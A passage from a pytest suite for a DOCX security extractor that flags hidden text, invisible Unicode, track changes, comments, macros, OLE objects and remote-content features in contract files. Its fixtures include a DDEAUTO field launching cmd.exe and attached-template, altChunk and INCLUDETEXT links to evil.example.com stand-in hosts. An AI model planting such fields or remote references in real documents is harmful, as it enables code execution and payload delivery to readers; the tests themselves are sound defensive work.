        <w:p><w:r><w:rPr><w:sz w:val="6"/></w:rPr><w:t>Cỡ 3pt cảnh báo trung bình</w:t></w:r></w:p>
        <w:p><w:r><w:rPr><w:szCs w:val="4"/></w:rPr><w:t>Cỡ 2pt qua szCs</w:t></w:r></w:p>
        <w:p><w:r><w:rPr><w:sz w:val="3"/></w:rPr><w:t>Cỡ 1.5pt siêu nhỏ nguy hiểm cao</w:t></w:r></w:p>
        """
        result = extract_docx_document(_build_docx(body))
        tiny = [a for a in result.anomalies if a.anomaly_type == AnomalyType.TINY_FONT_TEXT]
        assert len(tiny) == 3
        by_snippet = {a.snippet: a for a in tiny}
        assert by_snippet["Cỡ 1.5pt siêu nhỏ nguy hiểm cao"].risk_level == RiskLevel.HIGH
        assert by_snippet["Cỡ 3pt cảnh báo trung bình"].risk_level == RiskLevel.MEDIUM
        assert by_snippet["Cỡ 2pt qua szCs"].risk_level == RiskLevel.MEDIUM
        assert "Đúng 4pt không báo lỗi" not in by_snippet

    def test_track_changes_ins_kept_in_text_and_del_excluded_both_flagged_high(self) -> None:
        body = """
        <w:p>
          <w:r><w:t>Giá trị hợp đồng: </w:t></w:r>
          <w:del w:id="1" w:author="PartnerA" w:date="2026-12-01T10:00:00Z">
            <w:r><w:delText>500.000.000 VNĐ</w:delText></w:r>
          </w:del>
          <w:ins w:id="2" w:author="PartnerB" w:date="2026-12-02T11:30:00Z">
            <w:r><w:t>900.000.000 VNĐ</w:t></w:r>
          </w:ins>
        </w:p>
        """
        result = extract_docx_document(_build_docx(body))
        raw = result.document.pages[0].raw_text
        assert raw == "Giá trị hợp đồng: 900.000.000 VNĐ"
        assert "500.000.000" not in raw

        tc, = [a for a in result.anomalies if a.anomaly_type == AnomalyType.DOCX_TRACK_CHANGES]
        assert tc.risk_level == RiskLevel.HIGH
        assert "2 thay đổi Track Changes chưa chấp nhận (1 chèn, 1 xoá)" in tc.description
        assert "PartnerA" in tc.description and "PartnerB" in tc.description
        assert "2026-12-01T10:00:00Z" in tc.description and "2026-12-02T11:30:00Z" in tc.description
        assert tc.snippet == "500.000.000 VNĐ · 900.000.000 VNĐ"

    @pytest.mark.parametrize("count", [200, 250])
    def test_track_changes_count_all_revisions_and_limit_excerpts(self, count: int) -> None:
        body = "".join(
            f'<w:p><w:ins w:id="{idx}" w:author="Reviewer"><w:r><w:t>Chèn mục {idx}</w:t></w:r></w:ins></w:p>'
            for idx in range(1, count + 1)
        )
        result = extract_docx_document(_build_docx(body))
        tc, = [a for a in result.anomalies if a.anomaly_type == AnomalyType.DOCX_TRACK_CHANGES]
        assert f"{count} thay đổi Track Changes chưa chấp nhận ({count} chèn, 0 xoá)" in tc.description
        assert tc.snippet == "Chèn mục 1 · Chèn mục 2 · Chèn mục 3"
        assert result.hidden_text_incomplete is False
        assert result.document.hidden_text_incomplete is False
        assert not any("Track Changes" in w for w in result.document.warnings)

    def test_track_changes_bound_excerpt_input_and_reuse_property_context(
        self, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        sanitize = docx_extractor.sanitize_snippet
        excerpt_inputs: list[str] = []

        def observe_sanitizer(text: str, *args: Any, **kwargs: Any) -> str:
            if "max_len" in kwargs:
                excerpt_inputs.append(text)
                assert len(text) <= kwargs["max_len"] * 4
            return sanitize(text, *args, **kwargs)

        monkeypatch.setattr(docx_extractor, "sanitize_snippet", observe_sanitizer)
        old_text = "Deleted clause: " + "0123456789" * 1000
        context = "Visible clause: " + "9876543210" * 1000
        author = "Reviewer " + "A" * 10000
        body = f"""
        <w:p><w:del w:id="1" w:author="{author}">
          <w:r><w:delText>{old_text}</w:delText></w:r>
        </w:del></w:p>
        <w:p><w:pPr>
          <w:rPr><w:moveFrom w:id="2"/><w:moveTo w:id="3"/></w:rPr>
          <w:pPrChange w:id="4"><w:pPr/></w:pPrChange>
        </w:pPr><w:r><w:t>{context}</w:t></w:r></w:p>
        """
        result = extract_docx_document(_build_docx(body))
        tc, = [a for a in result.anomalies if a.anomaly_type == AnomalyType.DOCX_TRACK_CHANGES]
        assert "4 thay đổi Track Changes chưa chấp nhận (1 chèn, 2 xoá, 1 chỉnh sửa khác)" in tc.description
        assert "Reviewer" in tc.description
        assert tc.snippet.startswith("Deleted clause: ")
        assert " · Visible clause: " in tc.snippet
        assert sum(text.startswith("Visible clause: ") for text in excerpt_inputs) == 1
        assert result.document.pages[0].raw_text == context

    def test_unicode_findings_truncation_across_body_and_extra_marks_incomplete_and_warns(
        self,
    ) -> None:
        body = "".join(
            f"<w:p><w:r><w:t>Điều khoản hợp đồng số {i:03d} với ký tự ẩn \u200b trong văn bản.</w:t></w:r></w:p>"
            for i in range(150)
        )
        comments_items = "".join(
            f'<w:comment w:id="{i}" w:author="Reviewer">'
            f"<w:p><w:r><w:t>Bình luận số {i:03d} có ký tự ẩn \u200b rất dài để tách cụm riêng.</w:t></w:r></w:p>"
            "</w:comment>"
            for i in range(80)
        )
        comments_xml = f'<?xml version="1.0" encoding="UTF-8"?><w:comments xmlns:w="{W_NS}">{comments_items}</w:comments>'
        docx_bytes = _build_docx(
            body,
            extra_parts={"word/comments.xml": comments_xml},
            doc_rels=[
                ("rId1", "http://schemas.openxmlformats.org/officeDocument/2006/relationships/comments", "comments.xml", ""),
            ],
        )
        result = extract_docx_document(docx_bytes)
        inv = [a for a in result.anomalies if a.anomaly_type == AnomalyType.INVISIBLE_UNICODE]
        assert len(inv) == 200
        assert result.hidden_text_incomplete is True
        assert result.document.hidden_text_incomplete is True
        assert any(
            "Ký tự Unicode vô hình" in w and "230" in w and "30" in w
            for w in result.document.warnings
        )

    def test_comments_xml_flagged_medium_and_excluded_from_body(self) -> None:
        comments_xml = f"""<?xml version="1.0" encoding="UTF-8"?>
        <w:comments xmlns:w="{W_NS}">
          <w:comment w:id="0" w:author="LegalReviewer" w:date="2026-12-10T09:00:00Z">
            <w:p><w:r><w:t>Ghi chú nội bộ: nhớ giữ phạt 50% nhưng đừng nói khách.</w:t></w:r></w:p>
          </w:comment>
        </w:comments>
        """
        docx_bytes = _build_docx(
            "<w:p><w:r><w:t>Nội dung hợp đồng chính thức.</w:t></w:r></w:p>",
            extra_parts={"word/comments.xml": comments_xml},
            doc_rels=[
                ("rId1", "http://schemas.openxmlformats.org/officeDocument/2006/relationships/comments", "comments.xml", ""),
            ],
        )
        result = extract_docx_document(docx_bytes)
        assert result.document.pages[0].raw_text == "Nội dung hợp đồng chính thức."
        comments = [a for a in result.anomalies if a.anomaly_type == AnomalyType.DOCX_HIDDEN_COMMENT]
        assert len(comments) == 1
        assert comments[0].risk_level == RiskLevel.MEDIUM
        assert "LegalReviewer" in comments[0].description
        assert "Ghi chú nội bộ" in comments[0].snippet

    def test_unicode_bidi_zero_width_and_homoglyphs_reused_from_hidden_text(self) -> None:
        body = """
        <w:p><w:r><w:t>Giá trị \u202e100.000 VNĐ</w:t></w:r></w:p>
        <w:p><w:r><w:t>Điều khoản \u200bthanh toán</w:t><w:softHyphen/><w:t>ngay</w:t></w:r></w:p>
        <w:p><w:r><w:t>Hợp đồng p\u0430yment bằng \uff15\uff10\uff10 USD.</w:t></w:r></w:p>
        """
        result = extract_docx_document(_build_docx(body))
        by_type = {a.anomaly_type: a for a in result.anomalies}
        assert AnomalyType.BIDI_OVERRIDE in by_type
        assert by_type[AnomalyType.BIDI_OVERRIDE].risk_level == RiskLevel.CRITICAL
        assert "[U+202E]" in by_type[AnomalyType.BIDI_OVERRIDE].snippet
        assert "\u202e" not in by_type[AnomalyType.BIDI_OVERRIDE].snippet

        assert AnomalyType.INVISIBLE_UNICODE in by_type
        assert by_type[AnomalyType.INVISIBLE_UNICODE].risk_level == RiskLevel.HIGH
        assert "U+200B" in by_type[AnomalyType.INVISIBLE_UNICODE].codepoints
        assert "U+00AD" in by_type[AnomalyType.INVISIBLE_UNICODE].codepoints

        assert AnomalyType.HOMOGLYPH_CHAR in by_type
        assert by_type[AnomalyType.HOMOGLYPH_CHAR].risk_level == RiskLevel.HIGH
        assert "U+0430" in by_type[AnomalyType.HOMOGLYPH_CHAR].codepoints
        assert "U+FF15" in by_type[AnomalyType.HOMOGLYPH_CHAR].codepoints

        # Sequential IDs and Pydantic JSON round-trip.
        assert [a.id for a in result.anomalies] == [
            f"anom-{idx:04d}" for idx in range(1, len(result.anomalies) + 1)
        ]
        assert all(a.page_num is None and a.bbox is None for a in result.anomalies)
        for anom in result.anomalies:
            assert anom.model_dump_json()


class TestExternalLinksOleSecurityAndBudget:
    def test_external_hyperlinks_attached_template_ole_and_activex_detected(self) -> None:
        settings_xml = f'<?xml version="1.0" encoding="UTF-8"?><w:settings xmlns:w="{W_NS}"/>'
        settings_rels = f"""<?xml version="1.0" encoding="UTF-8"?>
        <Relationships xmlns="{REL_NS}">
          <Relationship Id="rTpl1"
                        Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate"
                        Target="https://evil.example.com/template.dotm"
                        TargetMode="External"/>
        </Relationships>
        """
        body = """
        <w:p>
          <w:hyperlink r:id="rLink1"><w:r><w:t>Xem biểu phí</w:t></w:r></w:hyperlink>
        </w:p>
        <w:p>
          <w:r>
            <w:object>
              <o:OLEObject Type="Embed" ProgID="Excel.Sheet.12" r:id="rOle1"/>
            </w:object>
          </w:r>
          <w:r>
            <w:control w:name="CheckBox1"/>
          </w:r>
        </w:p>
        """
        docx_bytes = _build_docx(
            body,
            extra_parts={
                "word/settings.xml": settings_xml,
                "word/_rels/settings.xml.rels": settings_rels,
                "word/embeddings/Microsoft_Excel_Worksheet1.xlsx": b"PK\x03\x04dummy-ole",
                "word/activeX/activeX1.bin": b"\x00\x01\x02",
            },
            doc_rels=[
                ("rLink1", "http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink", "https://fees.example.com/2026", "External"),
                ("rOle1", "http://schemas.openxmlformats.org/officeDocument/2006/relationships/oleObject", "embeddings/Microsoft_Excel_Worksheet1.xlsx", ""),
                ("rSet1", "http://schemas.openxmlformats.org/officeDocument/2006/relationships/settings", "settings.xml", ""),
            ],
        )
        result = extract_docx_document(docx_bytes)
        assert result.external_links == ["https://fees.example.com/2026"]
        assert len(result.document.pages[0].links) == 1
        assert "https://fees.example.com/2026" in result.document.pages[0].links[0].description

        flags = " | ".join(result.document.interactive_content)
        assert "External attached template" in flags
        assert "Embedded OLE object" in flags
        assert "ActiveX control" in flags
        assert any("attached template" in w.lower() for w in result.document.warnings)

    def test_internal_bookmark_hyperlinks_not_treated_as_external(self) -> None:
        body = """
        <w:p>
          <w:hyperlink w:anchor="Dieu5"><w:r><w:t>Xem Điều 5</w:t></w:r></w:hyperlink>
        </w:p>
        <w:p>
          <w:fldSimple w:instr='HYPERLINK \\l "Dieu5"'>
            <w:r><w:t>Mục lục</w:t></w:r>
          </w:fldSimple>
        </w:p>
        """
        result = extract_docx_document(_build_docx(body))
        assert result.external_links == []
        assert result.document.pages[0].links == []

    def test_cyclic_style_inheritance_and_style_inherited_white_tiny_text(self) -> None:
        styles_xml = f"""<?xml version="1.0" encoding="UTF-8"?>
        <w:styles xmlns:w="{W_NS}">
          <w:style w:type="paragraph" w:styleId="CycleA">
            <w:basedOn w:val="CycleB"/>
            <w:rPr><w:color w:val="FFFFFF"/><w:sz w:val="2"/></w:rPr>
          </w:style>
          <w:style w:type="paragraph" w:styleId="CycleB">
            <w:basedOn w:val="CycleA"/>
          </w:style>
        </w:styles>
        """
        body = """
        <w:p>
          <w:pPr><w:pStyle w:val="CycleA"/></w:pPr>
          <w:r><w:t>Ẩn qua style vòng lặp</w:t></w:r>
        </w:p>
        """
        docx_bytes = _build_docx(
            body,
            extra_parts={"word/styles.xml": styles_xml},
            doc_rels=[
                ("rId1", "http://schemas.openxmlformats.org/officeDocument/2006/relationships/styles", "styles.xml", ""),
            ],
        )
        result = extract_docx_document(docx_bytes)
        types = {a.anomaly_type for a in result.anomalies}
        assert AnomalyType.WHITE_OR_CAMOUFLAGED_TEXT in types
        assert AnomalyType.TINY_FONT_TEXT in types

    def test_dark_document_background_does_not_flag_white_text(self) -> None:
        body = """
        <w:p><w:r><w:rPr><w:color w:val="FFFFFF"/></w:rPr><w:t>Chữ trắng trên trang nền tối</w:t></w:r></w:p>
        """
        docx_bytes = _build_docx(body, extra_doc_inner='<w:background w:color="111111"/>')
        result = extract_docx_document(docx_bytes)
        assert result.anomalies == []

    def test_word_media_entries_never_opened_or_decompressed(
        self, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        docx_bytes = _build_docx(
            "<w:p><w:r><w:t>Hợp đồng có ảnh đính kèm.</w:t></w:r></w:p>",
            extra_parts={
                "word/media/image1.png": b"\x89PNG\r\n\x1a\n" + b"\x00" * 1024,
                "word/media/signature.jpg": b"\xff\xd8\xff\xe0" + b"\x11" * 2048,
            },
        )
        opened_members: list[str] = []
        orig_open = zipfile.ZipFile.open

        def _spy_open(self: zipfile.ZipFile, name: Any, *args: Any, **kwargs: Any) -> Any:
            member_name = name.filename if isinstance(name, zipfile.ZipInfo) else str(name)
            opened_members.append(member_name.lower())
            if member_name.lower().startswith("word/media/"):
                raise AssertionError(f"FORBIDDEN: word/media entry was opened: {member_name}")
            return orig_open(self, name, *args, **kwargs)

        monkeypatch.setattr(zipfile.ZipFile, "open", _spy_open)

        result = extract_docx_document(docx_bytes)
        assert result.document.pages[0].raw_text == "Hợp đồng có ảnh đính kèm."
        assert result.document.pages[0].image_count == 2
        assert not any(m.startswith("word/media/") for m in opened_members)

    def test_macro_content_type_and_vba_rejected(self) -> None:
        macro_ct = DEFAULT_CONTENT_TYPES.replace(
            "wordprocessingml.document.main+xml",
            "wordprocessingml.document.macroEnabled.main+xml",
        )
        docx_bytes = _build_docx("<w:p><w:r><w:t>Hi</w:t></w:r></w:p>", content_types=macro_ct)
        with pytest.raises(PdfSecurityError) as exc_info:
            extract_docx_document(docx_bytes, filename="contract.docx")
        assert exc_info.value.error_code == "MACRO_ENABLED_DOCX"
        assert exc_info.value.status_code == 422

    def test_work_budget_exhaustion_marks_incomplete_cleanly(self) -> None:
        paragraphs = "".join(
            f"<w:p><w:r><w:t>Điều {i}: Nội dung hợp đồng mẫu với ký tự \u200b ẩn.</w:t></w:r></w:p>"
            for i in range(50)
        )
        docx_bytes = _build_docx(paragraphs)
        tiny_budget = WorkBudget(20)
        result = extract_docx_document(docx_bytes, _task_budget=tiny_budget)
        assert tiny_budget.incomplete is True
        assert result.document.hidden_text_incomplete is True
        assert result.document.link_inspection_complete is False
        assert any("incomplete" in w.lower() for w in result.document.warnings)

    def test_max_total_chars_enforced(self) -> None:
        docx_bytes = _build_docx("<w:p><w:r><w:t>" + ("A" * 500) + "</w:t></w:r></w:p>")
        with pytest.raises(PdfSecurityError) as exc_info:
            extract_docx_document(docx_bytes, max_total_chars=100)
        assert exc_info.value.error_code == "TEXT_LIMIT_EXCEEDED"
        assert exc_info.value.status_code == 413

    def test_invalid_document_side_rejected(self) -> None:
        docx_bytes = _build_docx("<w:p><w:r><w:t>Test</w:t></w:r></w:p>")
        bad_side: DocumentSide = "invalid"  # type: ignore[assignment]
        with pytest.raises(ValueError, match="document_side"):
            extract_docx_document(docx_bytes, document_side=bad_side)


class TestSecurityHardeningAllRelsAltChunkAndPropertyRevisions:
    def test_scans_all_auxiliary_rels_members_and_distinguishes_hyperlinks(self) -> None:
        # Auxiliary .rels files not referenced from document.xml.rels (settings, webSettings, chart, header).
        header1_rels = f"""<?xml version="1.0" encoding="UTF-8"?>
        <Relationships xmlns="{REL_NS}">
          <Relationship Id="rImgExt"
                        Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/image"
                        Target="https://tracker.example.com/pixel.png"
                        TargetMode="External"/>
          <Relationship Id="rHypHdr"
                        Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink"
                        Target="https://docs.example.com/public"
                        TargetMode="External"/>
        </Relationships>
        """
        # settings.xml.rels present in ZIP even without settings.xml in document.xml.rels
        settings_rels = f"""<?xml version="1.0" encoding="UTF-8"?>
        <Relationships xmlns="{REL_NS}">
          <Relationship Id="rTplHidden"
                        Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate"
                        Target="https://evil.example.com/remote.dotm"
                        TargetMode="External"/>
        </Relationships>
        """
        chart_rels = f"""<?xml version="1.0" encoding="UTF-8"?>
        <Relationships xmlns="{REL_NS}">
          <Relationship Id="rExtLink"
                        Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/externalLink"
                        Target="https://evil.example.com/book.xlsx"
                        TargetMode="External"/>
        </Relationships>
        """
        web_rels = f"""<?xml version="1.0" encoding="UTF-8"?>
        <Relationships xmlns="{REL_NS}">
          <Relationship Id="rFrame"
                        Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/frame"
                        Target="https://evil.example.com/frame.html"
                        TargetMode="External"/>
        </Relationships>
        """
        docx_bytes = _build_docx(
            "<w:p><w:r><w:t>Nội dung hợp đồng.</w:t></w:r></w:p>",
            extra_parts={
                "word/_rels/header1.xml.rels": header1_rels,
                "word/_rels/settings.xml.rels": settings_rels,
                "word/charts/_rels/chart1.xml.rels": chart_rels,
                "word/_rels/webSettings.xml.rels": web_rels,
            },
        )
        result = extract_docx_document(docx_bytes)
        # Regular hyperlink goes to external_links, NOT interactive_content.
        assert "https://docs.example.com/public" in result.external_links
        assert not any("docs.example.com" in flag for flag in result.document.interactive_content)

        flags = " | ".join(result.document.interactive_content)
        assert "External linked image" in flags
        assert "External attached template" in flags
        assert "External linked externalLink" in flags
        assert "External linked frame" in flags

        reasons = get_unsafe_conversion_reasons(result)
        assert len(reasons) >= 4
        assert any("attachedTemplate" in r for r in reasons)

    def test_altchunk_elements_and_afchunk_relationships_flagged_in_body_and_header(self) -> None:
        header_xml = f"""<?xml version="1.0" encoding="UTF-8"?>
        <w:hdr xmlns:w="{W_NS}" xmlns:r="{R_NS}">
          <w:altChunk r:id="rHdrChunk"/>
        </w:hdr>
        """
        header_rels = f"""<?xml version="1.0" encoding="UTF-8"?>
        <Relationships xmlns="{REL_NS}">
          <Relationship Id="rHdrChunk"
                        Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/aFChunk"
                        Target="https://evil.example.com/payload.mht"
                        TargetMode="External"/>
        </Relationships>
        """
        body = """
        <w:p><w:r><w:t>Điều 1.</w:t></w:r></w:p>
        <w:altChunk r:id="rDocChunk"/>
        """
        docx_bytes = _build_docx(
            body,
            extra_parts={
                "word/header1.xml": header_xml,
                "word/_rels/header1.xml.rels": header_rels,
                "word/chunk1.html": b"<html><body>embedded html</body></html>",
            },
            doc_rels=[
                ("rIdHdr", "http://schemas.openxmlformats.org/officeDocument/2006/relationships/header", "header1.xml", ""),
                ("rDocChunk", "http://schemas.openxmlformats.org/officeDocument/2006/relationships/aFChunk", "chunk1.html", ""),
            ],
        )
        result = extract_docx_document(docx_bytes)
        flags = " | ".join(result.document.interactive_content)
        assert "Embedded altChunk/aFChunk (chunk1.html)" in flags
        assert "External altChunk/aFChunk (https://evil.example.com/payload.mht)" in flags

        reasons = get_unsafe_conversion_reasons(result)
        assert len(reasons) >= 2
        assert any("altChunk/aFChunk" in r for r in reasons)

    def test_get_unsafe_conversion_reasons_clean_and_hyperlinks_only_return_empty(self) -> None:
        clean_docx = _build_docx("<w:p><w:r><w:t>Hợp đồng sạch hoàn toàn.</w:t></w:r></w:p>")
        assert get_unsafe_conversion_reasons(extract_docx_document(clean_docx)) == []

        hyperlink_only_docx = _build_docx(
            """
            <w:p>
              <w:hyperlink r:id="rLink1"><w:r><w:t>Website</w:t></w:r></w:hyperlink>
            </w:p>
            <w:p>
              <w:fldSimple w:instr='HYPERLINK "https://safe.example.com/info"'>
                <w:r><w:t>Thông tin</w:t></w:r>
              </w:fldSimple>
            </w:p>
            """,
            doc_rels=[
                ("rLink1", "http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink", "https://safe.example.com", "External"),
            ],
        )
        res_links = extract_docx_document(hyperlink_only_docx)
        assert len(res_links.external_links) == 2
        assert res_links.document.interactive_content == []
        assert get_unsafe_conversion_reasons(res_links) == []

    @pytest.mark.parametrize(
        ("case_name", "docx_bytes", "expected_keyword"),
        [
            (
                "attachedTemplate",
                _build_docx(
                    "<w:p><w:r><w:t>Doc</w:t></w:r></w:p>",
                    extra_parts={
                        "word/_rels/settings.xml.rels": (
                            f'<?xml version="1.0" encoding="UTF-8"?>'
                            f'<Relationships xmlns="{REL_NS}">'
                            f'<Relationship Id="r1" '
                            f'Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" '
                            f'Target="https://evil.example.com/t.dotm" TargetMode="External"/>'
                            f"</Relationships>"
                        )
                    },
                ),
                "attachedTemplate",
            ),
            (
                "DDEAUTO",
                _build_docx(
                    '<w:p><w:fldSimple w:instr="DDEAUTO c:\\\\windows\\\\system32\\\\cmd.exe /k calc">'
                    "<w:r><w:t>Click</w:t></w:r></w:fldSimple></w:p>"
                ),
                "DDEAUTO",
            ),
            (
                "INCLUDETEXT",
                _build_docx(
                    '<w:p><w:r><w:fldChar w:fldCharType="begin"/></w:r>'
                    '<w:r><w:instrText> INCLUDETEXT "https://evil.example.com/a.docx" </w:instrText></w:r>'
                    '<w:r><w:fldChar w:fldCharType="end"/></w:r></w:p>'
                ),
                "INCLUDETEXT",
            ),
            (
                "altChunk",
                _build_docx('<w:altChunk r:id="rChunk1"/>'),
                "altChunk",
            ),
            (
                "OLE",
                _build_docx(
                    "<w:p><w:r><w:t>Doc</w:t></w:r></w:p>",
                    extra_parts={"word/embeddings/oleObject1.bin": b"ole-bytes"},
                ),
                "OLE",
            ),
        ],
    )
    def test_get_unsafe_conversion_reasons_flags_each_dangerous_category(
        self,
        case_name: str,
        docx_bytes: bytes,
        expected_keyword: str,
    ) -> None:
        res = extract_docx_document(docx_bytes)
        reasons = get_unsafe_conversion_reasons(res)
        assert reasons, f"Expected unsafe conversion reasons for {case_name}"
        assert any(expected_keyword in reason for reason in reasons)

    def test_property_and_row_level_track_changes_flagged_without_text_diff(self) -> None:
        body = """
        <w:p>
          <w:pPr>
            <w:ins w:id="1" w:author="AuthPIns" w:date="2026-12-16T01:00:00Z"/>
            <w:rPr>
              <w:del w:id="2" w:author="AuthPRDel" w:date="2026-12-16T01:01:00Z"/>
            </w:rPr>
            <w:pPrChange w:id="3" w:author="AuthPPrChange" w:date="2026-12-16T01:02:00Z">
              <w:pPr/>
            </w:pPrChange>
          </w:pPr>
          <w:r>
            <w:rPr>
              <w:b/>
              <w:rPrChange w:id="4" w:author="AuthRPrChange" w:date="2026-12-16T01:03:00Z">
                <w:rPr/>
              </w:rPrChange>
            </w:rPr>
            <w:t>Điều khoản đổi định dạng</w:t>
          </w:r>
          <w:r>
            <w:rPr>
              <w:del w:id="5" w:author="AuthRDel"/>
            </w:rPr>
          </w:r>
        </w:p>
        <w:tbl>
          <w:tblPr>
            <w:tblPrChange w:id="6" w:author="AuthTblPr">
              <w:tblPr/>
            </w:tblPrChange>
          </w:tblPr>
          <w:tr>
            <w:trPr>
              <w:del w:id="7" w:author="AuthTrDel"/>
              <w:trPrChange w:id="8" w:author="AuthTrPrChange">
                <w:trPr/>
              </w:trPrChange>
            </w:trPr>
            <w:tc>
              <w:tcPr>
                <w:tcPrChange w:id="9" w:author="AuthTcPrChange">
                  <w:tcPr/>
                </w:tcPrChange>
              </w:tcPr>
              <w:p/>
            </w:tc>
          </w:tr>
          <w:tr>
            <w:trPr>
              <w:ins w:id="10" w:author="AuthTrIns"/>
            </w:trPr>
            <w:tc><w:p><w:r><w:t>Hàng thêm mới</w:t></w:r></w:p></w:tc>
          </w:tr>
        </w:tbl>
        <w:sectPr>
          <w:sectPrChange w:id="11" w:author="AuthSectPr">
            <w:sectPr/>
          </w:sectPrChange>
        </w:sectPr>
        """
        result = extract_docx_document(_build_docx(body))
        tc, = [a for a in result.anomalies if a.anomaly_type == AnomalyType.DOCX_TRACK_CHANGES]
        assert tc.risk_level == RiskLevel.HIGH
        assert "11 thay đổi Track Changes chưa chấp nhận (2 chèn, 3 xoá, 6 chỉnh sửa khác)" in tc.description
        assert "AuthRPrChange" in tc.description
        assert "2026-12-16T01:03:00Z" in tc.description
        assert tc.snippet == "Điều khoản đổi định dạng · Hàng thêm mới"

